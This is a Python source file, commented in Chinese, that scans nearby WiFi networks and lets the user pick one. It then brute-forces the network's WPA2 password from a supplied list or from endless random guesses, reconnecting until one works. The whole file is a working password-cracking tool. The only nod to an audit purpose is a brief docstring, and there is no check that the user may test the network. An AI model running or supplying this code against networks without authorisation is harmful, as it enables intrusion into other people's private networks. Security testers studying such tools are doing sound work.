import time
import string
import random

from office.exceptions import MissingDependencyError


def _load_pywifi():
    """按需加载 pywifi。

    pywifi 属于可选依赖（仅本机 WiFi 审计场景需要），因此不在导入模块时
    强制依赖，缺失时给出可操作的报错。
    """
    try:
        import pywifi
        from pywifi import const
    except ImportError as exc:
        raise MissingDependencyError(
            "WiFi 相关功能依赖 pywifi，请先安装：pip install pywifi"
        ) from exc
    return pywifi, const


def _get_first_interface(wifi):
    """获取第一个无线网卡，没有可用网卡时给出明确提示。"""
    interfaces = wifi.interfaces()
    if not interfaces:
        raise RuntimeError('未检测到可用的无线网卡，请确认本机有无线网卡且已启用')
    return interfaces[0]


def _wait_until_disconnected(interface, timeout: float = 10.0, interval: float = 0.1) -> bool:
    """等待网卡断开连接。

    原实现用 ``while interface.status() == 4: pass`` 纯自旋等待，网卡状态异常时
    会占满一个 CPU 核心且永不返回；这里加 sleep 与超时保护。

    Returns:
        bool: 在超时前断开返回 True，超时后仍处于连接状态返回 False
    """
    waited = 0.0
    while interface.status() == 4 and waited < timeout:
        time.sleep(interval)
        waited += interval
    return interface.status() != 4


# WiFi扫描模块
def wifi_scan():
    pywifi, _ = _load_pywifi()
    # 初始化wifi
    wifi = pywifi.PyWiFi()
    # 使用第一个无线网卡
    interface = _get_first_interface(wifi)
    # 开始扫描
    interface.scan()
    for i in range(4):
        time.sleep(1)
        print('\r扫描可用 WiFi 中，请稍后。。。（' + str(3 - i), end='）')
    print('\r扫描完成！\n' + '-' * 38)
    print('\r{:4}{:6}{}'.format('编号', '信号强度', 'wifi名'))
    # 扫描结果，scan_results()返回一个集，存放的是每个wifi对象
    bss = interface.scan_results()
    # 存放wifi名的集合
    wifi_name_set = set()
    for w in bss:
        # 解决乱码问题
        wifi_name_and_signal = (100 + w.signal, w.ssid.encode('raw_unicode_escape').decode('utf-8'))
        wifi_name_set.add(wifi_name_and_signal)
    # 存入列表并按信号排序
    wifi_name_list = list(wifi_name_set)
    wifi_name_list = sorted(wifi_name_list, key=lambda a: a[0], reverse=True)
    num = 0
    # 格式化输出
    while num < len(wifi_name_list):
        print('\r{:<6d}{:<8d}{}'.format(num, wifi_name_list[num][0], wifi_name_list[num][1]))
        num += 1
    print('-' * 38)
    # 返回wifi列表
    return wifi_name_list


# WIFI破解模块
def wifi_password_crack(wifi_name, pwd_len, pwd_list):
    """尝试连接指定 WiFi 并返回可用密码。

    Args:
        wifi_name (str): 目标 WiFi 名称
        pwd_len (int): 随机密码长度（pwd_list 为空时使用）
        pwd_list (list): 待尝试的密码列表；为空时随机生成密码持续尝试

    Returns:
        str | None: 连接成功返回可用密码；密码列表全部试错后返回 None
    """
    pywifi, const = _load_pywifi()
    # 创建wifi对象
    wifi = pywifi.PyWiFi()
    # 创建网卡对象，为第一个wifi网卡
    interface = _get_first_interface(wifi)
    # 断开所有wifi连接
    interface.disconnect()
    # 等待其断开（带超时，避免无超时的忙等待占满 CPU）
    _wait_until_disconnected(interface)
    # 创建连接文件（对象）
    profile = pywifi.Profile()
    # wifi名称
    profile.ssid = wifi_name
    # 需要认证
    profile.auth = const.AUTH_ALG_OPEN
    # wifi默认加密算法
    profile.akm.append(const.AKM_TYPE_WPA2PSK)
    profile.cipher = const.CIPHER_TYPE_CCMP

    def try_connect(pwd):
        """用指定密码尝试连接，返回是否连接成功。

        接口状态为 4 代表连接成功（当尝试时间大于 1.5 秒之后则为错误密码，
        经测试正确密码一般都在 1.5 秒内连接；若要提高准确性可以调整为 2s 或
        以上，相应的暴力破解速度就会变慢）。
        """
        profile.key = pwd
        # 删除所有wifi连接文件
        interface.remove_all_network_profiles()
        # 设置新的wifi连接文件
        tmp_profile = interface.add_network_profile(profile)
        # 开始尝试连接
        print(f'\r正在利用密码 {pwd} 尝试破解 ing...')
        interface.connect(tmp_profile)
        time.sleep(5)
        return interface.status() == 4

    if pwd_list:
        for pwd in pwd_list:
            if try_connect(pwd):
                print(f'\r连接成功！密码为：{pwd}')
                return pwd
        print(f'{pwd_list}中，没有合适的密码')
        return None

    chars = string.digits + string.ascii_letters
    while True:
        pwd = ''.join(random.sample(chars * 10, pwd_len))
        if try_connect(pwd):
            print(f'\r连接成功！密码为：{pwd}')
            return pwd


# 主函数
def pwd4wifi_service(pwd_len, pwd_list=None):
    # 退出标致
    exit_flag = 0
    # 目标编号
    target_num = -1
    while not exit_flag:
        try:
            print('WiFi密码破解'.center(35, '-'))
            # 调用扫描模块，返回一个排序后的wifi列表
            wifi_list = wifi_scan()
            # 让用户选择要破解的wifi编号，并对用户输入的编号进行判断和异常处理
            choose_exit_flag = 0
            while not choose_exit_flag:
                try:
                    target_num = int(input('请选择你要尝试破解的wifi：'))
                    # 如果要选择的wifi编号在列表内，继续二次判断，否则重新输入
                    if target_num in range(len(wifi_list)):
                        # 二次确认
                        while not choose_exit_flag:
                            try:
                                choose = str(input(f'你选择要破解的WiFi名称是：{wifi_list[target_num][1]}，确定吗？（Y/N）'))
                                # 对用户输入进行小写处理，并判断
                                if choose.lower() == 'y':
                                    choose_exit_flag = 1
                                elif choose.lower() == 'n':
                                    break
                                # 处理用户其它字母输入
                                else:
                                    print('只能输入 Y/N 哦o(*￣︶￣*)o')
                            # 处理用户非字母输入
                            except ValueError:
                                print('只能输入 Y/N 哦o(*￣︶￣*)o')
                        # 退出破解
                        if choose_exit_flag == 1:
                            break
                        else:
                            print('请重新输入哦(*^▽^*)')
                except ValueError:
                    print('只能输入数字哦o(*￣︶￣*)o')
            # 密码破解，传入用户选择的wifi名称
            # 第一个参数是方法，第二个参数是方法的参数
            # t1 = threading.Thread(target=wifi_password_crack, args=(wifi_list[target_num][1], pwd_len,))  # target是要执行的函数名（不是函数），args是函数对应的参数，以元组的形式存在
            # t2 = threading.Thread(target=wifi_password_crack, args=(wifi_list[target_num][1], pwd_len,))  # target是要执行的函数名（不是函数），args是函数对应的参数，以元组的形式存在
            # t1.start()
            # t2.start()
            cracked_pwd = wifi_password_crack(wifi_list[target_num][1], pwd_len, pwd_list)
            if cracked_pwd is None:
                print('未找到可用的密码')
            print('-' * 38)
            exit_flag = 1
        except Exception as e:
            print(e)
            raise e


if __name__ == '__main__':
    pwd4wifi_service(pwd_len=8)
